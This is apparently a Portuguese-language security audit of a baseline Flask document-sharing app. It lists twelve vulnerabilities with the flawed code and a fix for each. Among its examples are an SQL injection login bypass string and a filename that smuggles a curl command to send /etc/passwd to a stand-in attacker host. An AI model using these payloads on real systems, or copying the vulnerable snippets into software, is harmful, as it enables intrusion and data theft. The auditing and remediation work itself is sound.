# Análise de Vulnerabilidades — Baseline

## Resumo Executivo

A análise do código baseline identificou **12 vulnerabilidades** distribuídas por três níveis de severidade, mais um conjunto de funcionalidades em falta que deverão ser implementadas com segurança desde o início. As vulnerabilidades críticas permitem, no estado atual, execução de comandos arbitrários no servidor e acesso total à base de dados sem quaisquer privilégios especiais.

| Severidade | Nº de vulnerabilidades |
|------------|----------------------|
| 🔴 Crítica  | 3 |
| 🟠 Alta     | 5 |
| 🟡 Média    | 4 |
| **Total**  | **12** |

---

## 🔴 Críticas

### V-01 — SQL Injection (dois pontos de injeção)

**Ficheiros:** `web/app/db.py`, `web/app/app.py`  
**Requisitos violados:** SR-20  
**Threats:** T-05

A função `prepare_query` em `utils.py` não usa parâmetros reais do psycopg2 — limita-se a fazer formatação de string Python, o que é equivalente a não ter proteção alguma.

```python
# db.py — VULNERÁVEL
query = "SELECT id, username, password, is_disabled FROM users WHERE username='%s'" % username
cur.execute(query)
```

```python
# app.py — VULNERÁVEL
query = """
    SELECT id, title, filename, uploaded_at
    FROM documents
    WHERE owner_id=%s
    ORDER BY uploaded_at DESC
""" % owner_id
cur.execute(query)
```

Um atacante pode injetar SQL no campo `username` do login (ex: `' OR '1'='1`) para contornar a autenticação ou extrair toda a base de dados, incluindo passwords.

**Correção:** Usar parâmetros reais do psycopg2 — passar os valores como segundo argumento de `cur.execute()`, nunca por formatação de string.

```python
# Correto
cur.execute("SELECT id, username, password, is_disabled FROM users WHERE username = %s", (username,))
```

---

### V-02 — OS Command Injection via nome de ficheiro

**Ficheiro:** `web/app/app.py` (função `extract_metadata`)  
**Requisitos violados:** SR-20  
**Threats:** T-07

O nome do ficheiro enviado pelo utilizador é concatenado diretamente numa chamada shell através de `os.popen()`:

```python
def extract_metadata(filename):
    cmd = utils.build("stat ", str(filename), " 2>&1")
    return utils.call(cmd)  # os.popen(cmd) — executa shell com input do utilizador!
```

Um ficheiro chamado `relatorio.pdf; curl http://attacker.com/$(cat /etc/passwd)` resultaria na execução do comando injetado no servidor.

**Correção:** Eliminar completamente a chamada shell. Usar `pathlib.Path.stat()` diretamente em Python, sem envolver o sistema operativo.

```python
import pathlib

def extract_metadata(filepath):
    p = pathlib.Path(filepath)
    stat = p.stat()
    return f"size={stat.st_size}, mtime={stat.st_mtime}"
```

---

### V-03 — `sanitize_filename` ineficaz

**Ficheiro:** `web/app/utils.py`, `web/app/app.py`  
**Requisitos violados:** SR-07, SR-18, SR-24  
**Threats:** T-04, T-07

A função `sanitize_filename` não oferece proteção real:

```python
def sanitize_filename(filename):
    filename = filename.strip()
    filename = filename.replace("\x00", "")
    filename = filename.replace("\\", "/")
    return filename  # não remove metacaracteres shell, não valida extensão
```

Agravante: o resultado desta função é calculado mas **ignorado** — o ficheiro é guardado com o nome original:

```python
filename = utils.sanitize_filename(uploaded_file.filename)  # calculado mas não usado
destination = upload_folder / uploaded_file.filename         # nome original usado aqui!
uploaded_file.save(destination)
```

Não existe validação de extensão nem de conteúdo (magic bytes). Qualquer ficheiro é aceite e guardado com o nome original, incluindo scripts executáveis.

**Correção:** Validar extensão contra allowlist, verificar magic bytes, e guardar com nome gerado pelo servidor (UUID):

```python
import uuid, magic

ALLOWED_EXTENSIONS = {".pdf", ".docx", ".txt", ".png", ".jpg"}

def save_upload_securely(uploaded_file, upload_folder):
    ext = pathlib.Path(uploaded_file.filename).suffix.lower()
    if ext not in ALLOWED_EXTENSIONS:
        raise ValueError("File type not allowed")

    content = uploaded_file.read()
    mime = magic.from_buffer(content, mime=True)
    # validar mime contra allowlist...

    safe_name = str(uuid.uuid4()) + ext
    destination = upload_folder / safe_name
    destination.write_bytes(content)
    return safe_name
```

---

## 🟠 Alta Severidade

### V-04 — IDOR em `/documents/<id>` (sem autenticação nem autorização)

**Ficheiro:** `web/app/app.py` (rota `document_details`)  
**Requisitos violados:** SR-03, SR-04, SR-21  
**Threats:** T-03, T-12

A rota de detalhes de documento não tem o decorator `@login_required` e tem um comentário explícito a admitir a falha:

```python
@app.route("/documents/<int:document_id>")
def document_details(document_id):
    # intentionally missing authorization check
    cur.execute(...)  # devolve o documento sem verificar quem pede
```

Qualquer pessoa, autenticada ou não, pode aceder a qualquer documento iterando o ID na URL (`/documents/1`, `/documents/2`, etc.).

**Correção:** Adicionar `@login_required` e verificar que `owner_id == session["user_id"]` ou que existe uma partilha explícita para o utilizador atual.

---

### V-05 — Lógica de autenticação quebrada + passwords em plaintext

**Ficheiro:** `web/app/app.py` (rota `login`)  
**Requisitos violados:** SR-01, SR-12  
**Threats:** T-01, T-02

Dois problemas graves na mesma função:

**5a. Precedência de operadores permite bypass total de autenticação para admin:**

```python
is_admin = username == "admin"

if user and (user[2] == password and not user[3]) or is_admin:
    # is_admin sozinho é suficiente — não verifica a password!
```

Qualquer pessoa que submeta `username=admin` entra na plataforma sem precisar de password correta, desde que o utilizador exista na base de dados.

**5b. Passwords comparadas em plaintext:**

```python
user[2] == password  # comparação direta — passwords guardadas em texto limpo
```

**Correção:** Corrigir a precedência dos operadores e introduzir hashing com `bcrypt` ou `argon2-cffi`.

```python
# Correto (com bcrypt)
if user and bcrypt.checkpw(password.encode(), user[2].encode()) and not user[3]:
    ...
```

---

### V-06 — IDOR em `/documents?user_id=X`

**Ficheiro:** `web/app/app.py` (rota `documents_page`)  
**Requisitos violados:** SR-03, SR-04  
**Threats:** T-12

O parâmetro `user_id` da query string é aceite sem validação e usado diretamente para listar documentos de outro utilizador:

```python
requested_user_id = flask.request.args.get("user_id")
owner_id = requested_user_id or current_user_id  # sem verificar se é o próprio!
docs = get_documents_for_user(cur, owner_id)
```

Um utilizador autenticado pode ver os documentos de qualquer outro utilizador acedendo a `/documents?user_id=2`.

**Correção:** Ignorar o parâmetro `user_id` externo ou restringir o seu uso a administradores. Um utilizador normal deve ver apenas os seus próprios documentos.

---

### V-07 — Sem sistema de roles / RBAC

**Ficheiro:** `web/app/app.py`  
**Requisitos violados:** SR-03, SR-11, SR-15, SR-16, SR-28  
**Threats:** T-16

A sessão Flask guarda apenas `user_id` e `username`. Não existe campo `role` na sessão nem na base de dados. O decorator `login_required` apenas verifica se o utilizador está autenticado — não verifica qual o seu papel.

Os endpoints de administração (`/admin/users`, `/admin/users/<id>/enable`, `/admin/users/<id>/disable`) estão planeados mas não implementados, e não existe infraestrutura de autorização por role para os proteger quando forem criados.

**Correção:** Adicionar coluna `role` à tabela `users` (valores: `user`, `reviewer`, `admin`), guardar o role na sessão no momento do login, e criar um decorator `admin_required` análogo ao `login_required`.

---

### V-08 — Sem proteção CSRF

**Ficheiros:** todos os templates com formulários  
**Requisitos violados:** SR-35  
**Threats:** T-08

Nenhum formulário inclui token CSRF. A sessão usa cookies sem `SameSite` configurado explicitamente. Qualquer página externa pode induzir um utilizador autenticado a submeter ações (upload, partilha, operações admin) sem o seu conhecimento.

**Correção:** Integrar `Flask-WTF` ou implementar o padrão synchronizer token manualmente. Configurar `SameSite=Strict` nos cookies de sessão.

---

## 🟡 Média Severidade

### V-09 — `SECRET_KEY` fraca e exposta no repositório

**Ficheiro:** `.env`  
**Requisitos violados:** SR-39  
**Threats:** T-14

```
SECRET_KEY=dev-secret-key
```

O ficheiro `.env` está presente no repositório (não está no `.gitignore` de forma eficaz) e contém uma chave secreta trivial. A `SECRET_KEY` do Flask é usada para assinar os cookies de sessão — conhecê-la permite forjar sessões arbitrárias.

**Correção:** Remover o `.env` do repositório, gerar uma chave forte (mínimo 32 bytes aleatórios), e injetar via secret store do CI/CD.

---

### V-10 — Sem rate limiting no endpoint de login

**Ficheiro:** `web/app/app.py`  
**Requisitos violados:** SR-13, SR-22  
**Threats:** T-02

O endpoint `/login` não tem qualquer limitação de tentativas. Um atacante pode fazer brute force ou credential stuffing sem qualquer obstáculo.

**Correção:** Integrar `Flask-Limiter` para limitar tentativas por IP e por conta, com lockout temporário após N falhas consecutivas.

---

### V-11 — Ficheiros guardados dentro da estrutura web

**Ficheiro:** `web/app/app.py`, `web/uploads/`  
**Requisitos violados:** SR-18  
**Threats:** T-04

A pasta `uploads/` está dentro de `web/`, potencialmente acessível diretamente pelo servidor web. Os ficheiros devem ser servidos exclusivamente através da aplicação, após verificação de autorização, e não diretamente pelo sistema de ficheiros.

**Correção:** Mover a pasta de uploads para fora da estrutura web e servir ficheiros via `flask.send_file()` apenas após autorização verificada.

---

### V-12 — Sem logging de eventos de segurança

**Ficheiros:** todos  
**Requisitos violados:** SR-08, SR-09, SR-25, SR-26  
**Threats:** T-11

Nenhum evento de segurança é registado: logins (com ou sem sucesso), acessos a documentos, uploads, ações administrativas. Em caso de incidente, não há qualquer trilha de auditoria.

**Correção:** Implementar um módulo de audit logging que registe, no mínimo: tentativas de autenticação (sucesso/falha), acesso e download de documentos, uploads, partilhas e ações administrativas.

---

## 🔵 Funcionalidades em falta (a implementar com segurança)

As seguintes rotas estão documentadas no código mas não implementadas. Devem ser criadas com os controlos de segurança corretos desde o início.

| Endpoint | Método | Descrição | Controlos obrigatórios |
|----------|--------|-----------|----------------------|
| `/documents/<id>/download` | GET | Download do próprio documento | `@login_required`, verificar `owner_id` |
| `/documents/<id>/share` | POST | Partilhar com outro utilizador | `@login_required`, verificar `owner_id`, CSRF token |
| `/shared` | GET | Listar documentos partilhados comigo | `@login_required` |
| `/shared/<id>/download` | GET | Download de documento partilhado | `@login_required`, verificar entrada em `document_shares` |
| `/admin/users` | GET | Listar utilizadores | `@admin_required` |
| `/admin/users/<id>/enable` | POST | Ativar conta | `@admin_required`, CSRF token, audit log |
| `/admin/users/<id>/disable` | POST | Desativar conta | `@admin_required`, CSRF token, audit log |

---

## Mapeamento de Prioridades para Implementação

| Prioridade | Vulnerabilidades | Racional |
|------------|-----------------|----------|
| **1ª — Crítica** | V-01, V-02, V-03 | Exploráveis por qualquer utilizador; levam a RCE ou dump total da BD |
| **2ª — Alta** | V-04, V-05, V-06, V-07, V-08 | Controlo de acesso quebrado; base para implementar endpoints em falta |
| **3ª — Média** | V-09, V-10, V-11, V-12 | Controlos de hardening e deteção |
| **4ª — Funcionalidades** | Endpoints em falta | Implementar após infraestrutura de segurança estar no lugar |